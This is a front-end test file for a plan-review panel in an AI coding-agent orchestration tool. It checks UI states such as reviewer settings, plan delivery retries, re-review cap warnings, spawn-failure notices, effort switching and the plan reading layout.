        reviewerModel: "opus",
        reviewerEffort: null,
        updatedAt: Date.now(),
      },
    };

    render(PlanPanel, { props: { session: session({ id }), onclose: vi.fn() } });

    const envText = document.querySelector(".envline")?.textContent ?? "";
    expect(envText).toContain("Review");
    await expect.element(page.getByText("unavailable · opus")).toBeVisible();
  });

  it("opens a persistent details popover with the settings path and docs link", async () => {
    const id = "s-env-pop";
    planGates.map = {
      [id]: {
        sessionId: id,
        planHash: "env-pop",
        decision: "approved",
        summary: "ok",
        body: "",
        findings: [],
        round: 0,
        cap: 3,
        approved: true,
        plan: "# Env plan",
        reviewerProvider: "claude",
        reviewerModel: null,
        reviewerEffort: null,
        updatedAt: Date.now(),
      },
    };

    render(PlanPanel, { props: { session: session({ id }), onclose: vi.fn() } });

    await page.getByLabelText("Where to change plan and review coding environments").click();
    await expect.element(page.getByText("Coding environment")).toBeVisible();
    await expect
      .element(page.getByText(/Settings -> CLIs -> Planner \(plan reviewer\)/))
      .toBeVisible();
    await expect
      .element(page.getByRole("link", { name: "Open configuration docs" }))
      .toHaveAttribute("href", `${DOCS_URL}reference/configuration/`);
  });

  it("closes the details popover with Escape while focus is inside it", async () => {
    const id = "s-env-pop-escape";
    planGates.map = {
      [id]: {
        sessionId: id,
        planHash: "env-pop-escape",
        decision: "approved",
        summary: "ok",
        body: "",
        findings: [],
        round: 0,
        cap: 3,
        approved: true,
        plan: "# Env plan",
        reviewerProvider: "claude",
        reviewerModel: null,
        reviewerEffort: null,
        updatedAt: Date.now(),
      },
    };

    render(PlanPanel, { props: { session: session({ id }), onclose: vi.fn() } });

    await page.getByLabelText("Where to change plan and review coding environments").click();
    const docsLink = document.querySelector<HTMLAnchorElement>(".env-pop a");
    docsLink?.focus();
    expect(document.activeElement).toBe(docsLink);
    await userEvent.keyboard("{Escape}");

    await expect.element(page.getByText("Coding environment")).not.toBeInTheDocument();
    await expect.element(page.getByRole("dialog", { name: m.planpanel_title() })).toBeVisible();
  });
});

describe("PlanPanel visual blocks", () => {
  it.each(["legacy approved", "legacy becomes approved", "versioned approved"])(
    "keeps the session planning and the build queue pending after answering a %s form",
    async (scenario) => {
      const bound = scenario === "versioned approved";
      const id = "queue-form";
      const active = session({ id, auto: false });
      const actual = await vi.importActual<typeof import("#lib/api.js")>("#lib/api.js");
      vi.mocked(replySession).mockImplementation(actual.replySession);
      vi.mocked(releasePlanGate).mockImplementation(actual.releasePlanGate);
      const blockId = bound ? "pq1-" + "a".repeat(60) : "planner-choice";
      const current = gate(id, {
        approved: scenario !== "legacy becomes approved",
        decision: scenario === "legacy becomes approved" ? "changes_requested" : "approved",
        blocks: [
          {
            type: "question-form",
            id: blockId,
            questions: [{ id: "scope", prompt: "Keep it?", kind: "freeform" }],
          },
        ],
      });
      const base = await commands.startPlanFormServer(active, current);
      const http = window.fetch.bind(window);
      onTestFinished(async () => {
        await http(base + "/fixture/stop", { method: "POST" });
      });
      vi.stubGlobal("fetch", (path: string, init?: RequestInit) => http(base + path, init));
      planGates.map = await getPlanGates();
      await render(PlanPanel, { props: { session: active, onclose: vi.fn() } });
      const input = page.getByPlaceholder(m.qform_freeform_placeholder());
      if (bound) {
        await input.fill("Disable it.");
        await userEvent.keyboard("{Enter}");
        await expect.element(page.getByText(m.qform_sent())).toBeVisible();
      } else {
        await expect.element(input).toBeDisabled();
        await http(base + "/fixture/approve", { method: "POST" });
        planGates.map = await getPlanGates();
        await expect.element(page.getByText(/planner terminal/i)).toBeVisible();
        await expect.element(input).toBeDisabled();
        input
          .element()
          .dispatchEvent(new KeyboardEvent("keydown", { key: "Enter", bubbles: true }));
        await expect
          .element(page.getByRole("button", { name: m.qform_submit() }))
          .not.toBeInTheDocument();
      }
      expect(await (await http(base + "/fixture/writes")).json()).toEqual(
        bound
          ? [
              {
                url: `/api/sessions/${id}/answer-plan-questions`,
                body: { answers: [{ blockId, questionId: "scope", text: "Disable it." }] },
              },
            ]
          : [],
      );
      expect((await listSessions())[0]?.planPhase).toBe("planning");
      expect(await getBuildQueue(id)).toMatchObject({
        approved: false,
        steps: [{ status: "pending" }],
      });
    },
  );

  it.each(["confirm", "retry"] as const)(
    "sends %s only for the displayed uncertain delivery",
    async (action) => {
      const post = vi.fn(async () => Response.json({ ok: true }));
      vi.stubGlobal("fetch", post);
      const id = "unconfirmed";
      planGates.map = {
        [id]: gate(id, {
          decisionDelivery: { id: "d2", threadId: "thread-7", status: "uncertain" },
        }),
      };
      await render(PlanPanel, { props: { session: session({ id }), onclose: vi.fn() } });
      await expect.element(page.getByText("thread-7", { exact: true })).toBeVisible();
      await page
        .getByRole("button", { name: action === "retry" ? "Retry delivery" : "Confirm receipt" })
        .click();
      expect(post).toHaveBeenCalledExactlyOnceWith(
        `/api/sessions/${id}/plan-delivery/${action}`,
        expect.objectContaining({ method: "POST", body: JSON.stringify({ id: "d2" }) }),
      );
    },
  );

  it("copies the stored planner message unchanged and identifies its target thread", async () => {
    const write = vi.spyOn(navigator.clipboard, "writeText").mockResolvedValue();
    const post = vi.fn(async () => Response.json({ ok: true }));
    vi.stubGlobal("fetch", post);
    try {
      // This is the server's stored, sanitized output (including its literal-marker replacement).
      const text =
        "Automatic planning instruction d1\n⟦UNTRUSTED:question:nonce⟧\nKeep töne? [fence-token removed]\n⟦/UNTRUSTED:question:nonce⟧\n";
      const delivery = { id: "d1", threadId: "planner-thread-7", text };
      planGates.map = { copy: gate("copy", { manualDelivery: delivery }) };
      await render(PlanPanel, { props: { session: session({ id: "copy" }), onclose: vi.fn() } });
      await expect.element(page.getByText(delivery.threadId, { exact: true })).toBeVisible();
      expect(document.querySelector(".manual-delivery pre")?.textContent).toBe(text);
      await page.getByRole("button", { name: "Copy", exact: true }).click();
      expect(write).toHaveBeenCalledExactlyOnceWith(text);
      expect(page.getByRole("button", { name: "Retry delivery" }).elements()).toHaveLength(0);
      await page.getByRole("button", { name: "Confirm receipt" }).click();
      expect(post).toHaveBeenCalledWith(
        "/api/sessions/copy/plan-delivery/confirm",
        expect.objectContaining({ method: "POST", body: JSON.stringify({ id: delivery.id }) }),
      );
    } finally {
      write.mockRestore();
    }
  });

  it("augments: shows caption + VisualReview blocks above plan markdown when blocks present", async () => {
    const id = "s-blocks";
    // Seed the plan gate with blocks AND plan text before render.
    planGates.map = {
      [id]: gate(id, {
        summary: "looks good",
        plan: "# Real plan markdown",
        blocks: [
          { type: "rich-text", id: "b1", markdown: "Approach overview text" },
          {
            type: "question-form",
            id: "b2",
            questions: [
              {
                id: "q1",
                prompt: "Which database engine?",
                kind: "single",
                options: ["pg", "sqlite"],
              },
            ],
          },
        ],
      }),
    };

    render(PlanPanel, {
      props: { session: session({ id }), onclose: vi.fn() },
    });

    // Caption must be visible.
    await expect
      .element(page.getByText("Proposed — not yet built · the plan text below is authoritative"))
      .toBeVisible();

    // QuestionFormBlock renders the prompt synchronously.
    await expect.element(page.getByText("Which database engine?")).toBeVisible();

    // The plan markdown renders asynchronously via marked+DOMPurify.
    await expect.element(page.getByText("Real plan markdown")).toBeVisible();
  });

  it("markdown only: no caption when gate has no blocks", async () => {
    const id = "s-no-blocks";
    planGates.map = {
      [id]: gate(id, { summary: "ok", plan: "# Plan without blocks" }),
    };

    render(PlanPanel, {
      props: { session: session({ id }), onclose: vi.fn() },
    });

    // Plan markdown renders.
    await expect.element(page.getByText("Plan without blocks")).toBeVisible();

    // Caption must NOT be present.
    expect(document.querySelector(".plan-blocks-caption")).toBeNull();
  });
});

// ── #1759: an at-cap re-review must not read as a landed round ────────────────

describe("PlanPanel at-cap re-review", () => {
  it("warns that an at-cap re-review's findings won't reach the agent, and offers Resume", async () => {
    const id = "s-atcap-note";
    planGates.map = {
      [id]: gate(id, { decision: "changes_requested", round: 3, cap: 3, approved: false }),
    };
    vi.mocked(reviewPlan).mockResolvedValue("started-at-cap");

    render(PlanPanel, { props: { session: session({ id }), onclose: vi.fn() } });

    await page.getByRole("button", { name: m.planpanel_review_again() }).click();

    // A REAL run started (never a failure note) — but the operator is told its findings won't be
    // steered back, and Resume (which does deliver) stays on offer.
    await expect.element(page.getByText(m.planpanel_review_at_cap())).toBeVisible();
    expect(document.querySelector(".note.err")).toBeNull();
    await expect
      .element(page.getByRole("button", { name: m.planpanel_quota_resume() }))
      .toBeVisible();
  });

  it("doesn't name Resume while the re-review is in flight — that's exactly when the CTA is hidden", async () => {
    const id = "s-atcap-inflight";
    planGates.map = {
      [id]: gate(id, { decision: "changes_requested", round: 3, cap: 3, approved: false }),
    };
    vi.mocked(reviewPlan).mockResolvedValue("started-at-cap");

    render(PlanPanel, { props: { session: session({ id }), onclose: vi.fn() } });

    await page.getByRole("button", { name: m.planpanel_review_again() }).click();
    // The WS reviewing flag lands — canShowPlanStallActions requires !reviewing, so Resume/Dismiss
    // come off screen for the whole run. The note is set on the click, i.e. inside that very window.
    planGates.reviewing = { [id]: true };

    await expect.element(page.getByText(m.planpanel_review_at_cap_no_resume())).toBeVisible();
    expect(
      [...document.querySelectorAll("button")].some(
        (b) => b.textContent?.trim() === m.planpanel_quota_resume(),
      ),
    ).toBe(false);
  });

  it("keeps the at-cap warning for an ERROR gate at the cap (the server's hold ignores decision)", async () => {
    const id = "s-atcap-error";
    // An `error` verdict carries its round and stays re-reviewable; its next request-changes verdict
    // is held by the same `round >= cap` hold. Narrowing this panel on `changes_requested` would clear
    // the note the server just told us to show.
    planGates.map = {
      [id]: gate(id, { decision: "error", round: 3, cap: 3, approved: false, findings: [] }),
    };
    vi.mocked(reviewPlan).mockResolvedValue("started-at-cap");

    render(PlanPanel, { props: { session: session({ id }), onclose: vi.fn() } });

    await page.getByRole("button", { name: m.planpanel_review_again() }).click();

    // …but with the variant that does NOT point at Resume: canShowPlanStallActions renders it only
    // for a changes_requested verdict, so on an error gate that CTA is not on screen. Never name a
    // button the operator can't see.
    await expect.element(page.getByText(m.planpanel_review_at_cap_no_resume())).toBeVisible();
    // The Resume CONTROL is genuinely absent here (the note only explains when it will appear).
    expect(
      [...document.querySelectorAll("button")].some(
        (b) => b.textContent?.trim() === m.planpanel_quota_resume(),
      ),
    ).toBe(false);
  });

  it("tells the operator a sub-cap re-review spends a rework round", async () => {
    const id = "s-spend";
    planGates.map = {
      [id]: gate(id, { decision: "changes_requested", round: 1, cap: 3, approved: false }),
    };

    render(PlanPanel, { props: { session: session({ id }), onclose: vi.fn() } });

    await expect
      .element(page.getByRole("button", { name: m.planpanel_review_again() }))
      .toHaveAttribute("title", m.plangate_review_spends_round({ round: 1, cap: 3 }));
  });
});

// ── #1944: the refusal block is the ONE surface a refused plan-gate spawn has ──
//
// Finding 5: the previously claimed recourse never rendered. `planStalled` derives from
// canShowPlanStallActions, which requires `gate?.decision === "changes_requested" && round >= cap`
// — and a refusal writes NO gate row, so borrowing that predicate leaves the operator with nothing.

const failedNotice = (id: string, over: Record<string, unknown> = {}) => ({
  sessionId: id,
  kind: "plan" as const,
  severity: "failed" as const,
  reason: "over-budget" as const,
  detail: "prompt is 404813 bytes, 273742 over the 131071-byte spawn budget",
  steers: 1,
  inputKey: "hash",
  updatedAt: 1,
  ...over,
});

describe("#1944 spawn-failure block", () => {
  it("renders with NO plan_gates row at all — the case the stall predicate misses", () => {
    spawnNotices.map = { s1: [failedNotice("s1")] };
    render(PlanPanel, { props: { session: session({ id: "s1" }), onclose: vi.fn() } });

    // No gate was seeded, so canShowPlanStallActions is false and Resume/Dismiss are absent...
    expect(document.body.textContent).not.toContain(m.planpanel_quota_resume());
    // ...yet the operator still gets the block, the cause, and the required action.
    expect(document.body.textContent).toContain(m.spawnnotice_plan_failed_title());
    expect(document.body.textContent).toContain("273742 over");
    expect(document.body.textContent).toContain(m.spawnnotice_plan_failed_action());
  });

  it("names shortening the plan as the fix, rather than implying Retry resolves it", () => {
    spawnNotices.map = { s1: [failedNotice("s1")] };
    render(PlanPanel, { props: { session: session({ id: "s1" }), onclose: vi.fn() } });
    expect(m.spawnnotice_plan_failed_action()).toContain(".shepherd-plan.md");
    expect(document.body.textContent).toContain(m.spawnnotice_retry());
  });

  it("is absent when the notice is only a CLAMP (the review did run)", () => {
    spawnNotices.map = { s1: [failedNotice("s1", { severity: "clamped", reason: null })] };
    render(PlanPanel, { props: { session: session({ id: "s1" }), onclose: vi.fn() } });
    expect(document.body.textContent).not.toContain(m.spawnnotice_plan_failed_title());
  });

  it("is absent when there is no notice at all", () => {
    render(PlanPanel, { props: { session: session({ id: "s1" }), onclose: vi.fn() } });
    expect(document.body.textContent).not.toContain(m.spawnnotice_plan_failed_title());
  });

  it("Retry posts the clear and reports back", async () => {
    spawnNotices.map = { s1: [failedNotice("s1")] };
    render(PlanPanel, { props: { session: session({ id: "s1" }), onclose: vi.fn() } });

    await userEvent.click(page.getByRole("button", { name: m.spawnnotice_retry() }));
    expect(vi.mocked(retrySpawnNotice)).toHaveBeenCalledWith("s1", "plan");
    await expect.element(page.getByText(m.spawnnotice_retry_queued())).toBeInTheDocument();
  });
});

describe("PlanPanel effort switch (#3434)", () => {
  it("shows the effort in force, not the planning selection, in the Plan environment", async () => {
    const id = "s-active";
    planGates.map = { [id]: gate(id) };
    render(PlanPanel, {
      props: {
        session: session({ id, agentProvider: "claude", effort: "xhigh", activeEffort: "low" }),
        onclose: vi.fn(),
      },
    });
    await expect.element(page.getByText("Claude Code · default · Low")).toBeVisible();
  });

  it("warns on a withheld Go and offers Retry Go + Go at planning effort", async () => {
    const id = "s-withheld";
    planGates.map = { [id]: gate(id, { effortSwitchError: "unconfirmed" }) };
    const onclose = vi.fn();
    render(PlanPanel, {
      props: { session: session({ id, effort: "xhigh", executionEffort: "medium" }), onclose },
    });
    await expect
      .element(page.getByText(m.effort_switch_withheld_unconfirmed({ effort: "Medium" })))
      .toBeVisible();

    await userEvent.click(page.getByRole("button", { name: m.effort_switch_retry_go() }));
    expect(releasePlanGate).toHaveBeenLastCalledWith(id, { planHash: "hash" });
    await userEvent.click(page.getByRole("button", { name: m.effort_switch_go_planning() }));
    expect(releasePlanGate).toHaveBeenLastCalledWith(id, {
      planHash: "hash",
      skipEffortSwitch: true,
    });
    expect(onclose).toHaveBeenCalled();
  });

  it("keeps the panel open and shows the warning when Go answers 409 busy", async () => {
    const id = "s-busy";
    planGates.map = { [id]: gate(id) };
    vi.mocked(releasePlanGate).mockResolvedValue({ ok: false, code: "busy" });
    const onclose = vi.fn();
    render(PlanPanel, {
      props: { session: session({ id, executionEffort: "low" }), onclose },
    });
    await userEvent.click(page.getByRole("button", { name: m.planpanel_go() }));
    await expect
      .element(page.getByText(m.effort_switch_withheld_busy({ effort: "Low" })))
      .toBeVisible();
    await expect
      .element(page.getByRole("button", { name: m.effort_switch_go_planning() }))
      .toBeVisible();
    expect(onclose).not.toHaveBeenCalled();
  });

  it("shows an action-free notice when the planning effort was not restored", async () => {
    const id = "s-restore";
    planGates.map = {
      [id]: gate(id, {
        approved: false,
        decision: "changes_requested",
        effortSwitchError: "restore_skipped",
      }),
    };
    render(PlanPanel, {
      props: {
        session: session({ id, effort: "xhigh", activeEffort: "medium" }),
        onclose: vi.fn(),
      },
    });
    await expect
      .element(page.getByText(m.effort_switch_not_restored({ effort: "Medium" })))
      .toBeVisible();
    await expect
      .element(page.getByRole("button", { name: m.effort_switch_retry_go() }))
      .not.toBeInTheDocument();
  });
});

// ── #3515: the plan reads like the epic draft ─────────────────────────────────

const READING_PLAN = [
  "# Plan: Reading",
  "## Goal",
  "Read like an epic.",
  "## Steps",
  "1. **First step** does a thing.",
  "2. **Second step** does another.",
  "## Approach",
  "### Server",
  "Server text.",
  "### UI",
  "UI text.",
].join("\n");

const NOTED_BODY =
  "## Verdict\nThe plan holds.\n\nSuggestions (non-blocking):\n- Name the seam.\n- Cap the contents.";

describe("PlanPanel reading layout (#3515)", () => {
  afterEach(async () => {
    vi.restoreAllMocks();
    await page.viewport(414, 896);
  });

  const toc = () => page.getByRole("navigation", { name: m.planpanel_toc_label() });
  // Each approval figure as [label, value].
  const releaseFigures = () =>
    [...document.querySelectorAll(".release dd")].map((dd) =>
      [...dd.children].map((c) => c.textContent),
    );

  it("jumps from the contents to a part, a numbered step and a ### heading", async () => {
    await page.viewport(1440, 900);
    const id = "s-toc";
    planGates.map = { [id]: gate(id, { plan: READING_PLAN }) };
    const scroll = vi.spyOn(HTMLElement.prototype, "scrollIntoView");
    render(PlanPanel, { props: { session: session({ id }), onclose: vi.fn() } });
    const items = '[data-anchor="part-1"] .md-body > ol > li';
    await expect.poll(() => document.querySelectorAll(items).length).toBe(2);

    await toc().getByRole("button", { name: "Steps", exact: true }).click();
    expect(scroll.mock.contexts.at(-1)).toBe(document.querySelector('[data-anchor="part-1"]'));

    await toc().getByRole("button", { name: "Second step" }).click();
    expect(scroll.mock.contexts.at(-1)).toBe(document.querySelectorAll(items)[1]);

    await toc().getByRole("button", { name: "UI", exact: true }).click();
    expect(scroll.mock.contexts.at(-1)).toBe(
      document.querySelectorAll('[data-anchor="part-2"] .md-body > h3')[1],
    );

    await toc().getByRole("button", { name: m.planpanel_verdict() }).click();
    expect(scroll.mock.contexts.at(-1)).toBe(document.querySelector('[data-anchor="verdict"]'));
  });

  it("puts an approved verdict first: summary, notes, the rationale folded without them", async () => {
    await page.viewport(1440, 900);
    const id = "s-card-approved";
    planGates.map = {
      [id]: gate(id, { summary: "Sound plan.", body: NOTED_BODY, plan: READING_PLAN }),
    };
    render(PlanPanel, { props: { session: session({ id }), onclose: vi.fn() } });

    const card = page.getByRole("region", { name: m.planpanel_verdict() });
    await expect
      .element(
        card.getByText(m.planpanel_verdict_head({ decision: m.planpanel_verdict_approved() })),
      )
      .toBeVisible();
    await expect.element(card.getByText("Sound plan.")).toBeVisible();
    await expect.element(card.getByText(m.planpanel_notes_head())).toBeVisible();
    await expect.element(card.getByText("Cap the contents.")).toBeVisible();
    // The card renders before the plan document.
    const verdictEl = document.querySelector('[data-anchor="verdict"]')!;
    expect(
      verdictEl.compareDocumentPosition(document.querySelector(".plan-doc")!) &
        Node.DOCUMENT_POSITION_FOLLOWING,
    ).toBeTruthy();

    const rationale = verdictEl.querySelector("details")!;
    expect(rationale.open).toBe(false);
    await expect.poll(() => rationale.textContent).toContain("The plan holds.");
    expect(rationale.textContent).not.toContain("Cap the contents.");

    // Approval figures beside the contents: no round (an approval resets it), 0 blocking, 2 notes.
    expect(releaseFigures()).toEqual([
      [m.planpanel_release_findings(), "0"],
      [m.planpanel_release_notes(), "2"],
    ]);
  });

  it("shows what the reviewer verified with check marks, folded out of the rationale", async () => {
    await page.viewport(1440, 900);
    const id = "s-card-checked";
    planGates.map = {
      [id]: gate(id, {
        approved: false,
        decision: "changes_requested",
        findings: ["Fix the seam."],
        body: `${NOTED_BODY}\n\nChecked:\n- All symbols resolve.\n- Steps fit the \`task\`.`,
        plan: READING_PLAN,
      }),
    };
    render(PlanPanel, { props: { session: session({ id }), onclose: vi.fn() } });

    const card = page.getByRole("region", { name: m.planpanel_verdict() });
    await expect.element(card.getByText(m.planpanel_checked_head())).toBeVisible();
    await expect.element(card.getByText("All symbols resolve.")).toBeVisible();
    const list = document.querySelector<HTMLElement>(".verdict .checked ul")!;
    expect(getComputedStyle(list).listStyleType).toContain("✓");
    expect(list.querySelectorAll("li")).toHaveLength(2);

    // Findings lead, then what was verified, then the notes.
    const labels = [...document.querySelectorAll(".verdict .vlabel")].map((el) => el.textContent);
    expect(labels).toEqual([
      m.planpanel_findings_blocking(),
      m.planpanel_checked_head(),
      m.planpanel_notes_head(),
    ]);

    const rationale = document.querySelector(".verdict details")!;
    await expect.poll(() => rationale.textContent).toContain("The plan holds.");
    expect(rationale.textContent).not.toContain("All symbols resolve.");
    // The verified items are not approval figures.
    expect(releaseFigures()).toContainEqual([m.planpanel_release_notes(), "2"]);
  });

  it("shows no checked column for a verdict without the section", async () => {
    await page.viewport(1440, 900);
    const id = "s-card-unchecked";
    planGates.map = {
      [id]: gate(id, { summary: "Sound plan.", body: NOTED_BODY, plan: READING_PLAN }),
    };
    render(PlanPanel, { props: { session: session({ id }), onclose: vi.fn() } });

    const card = page.getByRole("region", { name: m.planpanel_verdict() });
    await expect.element(card.getByText(m.planpanel_notes_head())).toBeVisible();
    await expect.element(card.getByText(m.planpanel_checked_head())).not.toBeInTheDocument();
    expect(document.querySelector(".verdict .checked")).toBeNull();
  });

  it("leads a changes-requested verdict with its blocking findings", async () => {
    await page.viewport(1440, 900);
    const id = "s-card-changes";
    planGates.map = {
      [id]: gate(id, {
        decision: "changes_requested",
        approved: false,
        round: 1,
        cap: 3,
        findings: ["Name the test seam."],
        body: NOTED_BODY,
        plan: READING_PLAN,
      }),
    };
    render(PlanPanel, { props: { session: session({ id }), onclose: vi.fn() } });

    const card = page.getByRole("region", { name: m.planpanel_verdict() });
    await expect.element(card.getByText("Name the test seam.")).toBeVisible();
    await expect.element(card.getByText("Cap the contents.")).toBeVisible();
    const findingsHead = document.querySelector(".verdict .findings-head")!;
    const notesHead = [...document.querySelectorAll(".verdict .vlabel")].find(
      (el) => el.textContent === m.planpanel_notes_head(),
    )!;
    expect(
      findingsHead.compareDocumentPosition(notesHead) & Node.DOCUMENT_POSITION_FOLLOWING,
    ).toBeTruthy();
    expect(document.querySelector(".verdict")!.classList).toContain("changes");
    expect(releaseFigures()[0]).toEqual([
      m.planpanel_release_round(),
      m.planpanel_release_round_value({ round: 1, cap: 3 }),
    ]);
  });

  it.each([
    [1440, 900],
    [390, 844],
  ])(
    "keeps header and footer in place while the plan scrolls, without a sideways page at %ipx",
    async (width, height) => {
      await page.viewport(width, height);
      const id = `s-scroll-${width}`;
      const wide = `| ${Array.from({ length: 12 }, (_, i) => `column ${i}`).join(" | ")} |`;
      const plan = [
        "# Long plan",
        ...Array.from({ length: 14 }, (_, i) => `## Part ${i}\n${"Running text. ".repeat(40)}`),
        `## Table\n${wide}\n|${" --- |".repeat(12)}\n${wide}`,
        `\`\`\`\n${"x".repeat(400)}\n\`\`\``,
      ].join("\n\n");
      planGates.map = { [id]: gate(id, { plan, body: NOTED_BODY }) };
      render(PlanPanel, { props: { session: session({ id }), onclose: vi.fn() } });
      await expect.element(page.getByRole("heading", { name: "Long plan" })).toBeVisible();
      await expect.poll(() => document.querySelector(".plan-doc table")).not.toBeNull();

      const body = document.querySelector<HTMLElement>(".card .body")!;
      const head = document.querySelector(".chead")!;
      const foot = document.querySelector(".foot")!;
      const before = [head.getBoundingClientRect().top, foot.getBoundingClientRect().bottom];
      body.scrollTop = 800;
      await new Promise((resolve) => requestAnimationFrame(resolve));
      expect(body.scrollTop).toBeGreaterThan(0);
      expect([head.getBoundingClientRect().top, foot.getBoundingClientRect().bottom]).toEqual(
        before,
      );
      expect(foot.getBoundingClientRect().bottom).toBeLessThanOrEqual(window.innerHeight);
      expect(document.documentElement.scrollWidth).toBeLessThanOrEqual(window.innerWidth);
      expect(body.scrollWidth).toBeLessThanOrEqual(body.clientWidth);
      expect(head.scrollWidth).toBeLessThanOrEqual(head.clientWidth);
    },
  );

  it("folds the contents above the plan on a phone and folds it again after a jump", async () => {
    await page.viewport(390, 844);
    const id = "s-toc-mobile";
    planGates.map = { [id]: gate(id, { plan: READING_PLAN }) };
    render(PlanPanel, { props: { session: session({ id }), onclose: vi.fn() } });

    const toggle = toc().getByRole("button", { name: m.planpanel_toc_label(), exact: true });
    const listShown = () => getComputedStyle(document.querySelector(".toc-list")!).display;
    await expect.element(toggle).toHaveAttribute("aria-expanded", "false");
    expect(listShown()).toBe("none");

    await toggle.click();
    await expect.element(toggle).toHaveAttribute("aria-expanded", "true");
    expect(listShown()).toBe("flex");
    await toc().getByRole("button", { name: "Goal", exact: true }).click();
    await expect.element(toggle).toHaveAttribute("aria-expanded", "false");
    expect(listShown()).toBe("none");
  });

  it("offers only the Read view, pressed", async () => {
    const id = "s-modes";
    planGates.map = { [id]: gate(id) };
    render(PlanPanel, { props: { session: session({ id }), onclose: vi.fn() } });

    const group = page.getByRole("group", { name: m.planpanel_mode_label() });
    await expect.element(group).toBeVisible();
    expect(group.getByRole("button").elements()).toHaveLength(1);
    await expect
      .element(group.getByRole("button", { name: m.planpanel_mode_read() }))
      .toHaveAttribute("aria-pressed", "true");
  });

  it("steers a note to the planning agent while planning, and offers none during execution", async () => {
    const id = "s-note";
    planGates.map = { [id]: gate(id) };
    const { rerender } = await render(PlanPanel, {
      props: { session: session({ id }), onclose: vi.fn() },
    });

    const input = page.getByRole("textbox", {
      name: m.planpanel_note_label({ agent: m.agent_provider_claude() }),
    });
    await input.fill("Keep the old endpoint.");
    await userEvent.keyboard("{Enter}");
    expect(vi.mocked(replySession)).toHaveBeenCalledWith(id, "Keep the old endpoint.");
    await expect.element(input).toHaveValue("");

    await rerender({ session: session({ id, planPhase: "executing" }), onclose: vi.fn() });
    await expect.element(input).not.toBeInTheDocument();
  });
});
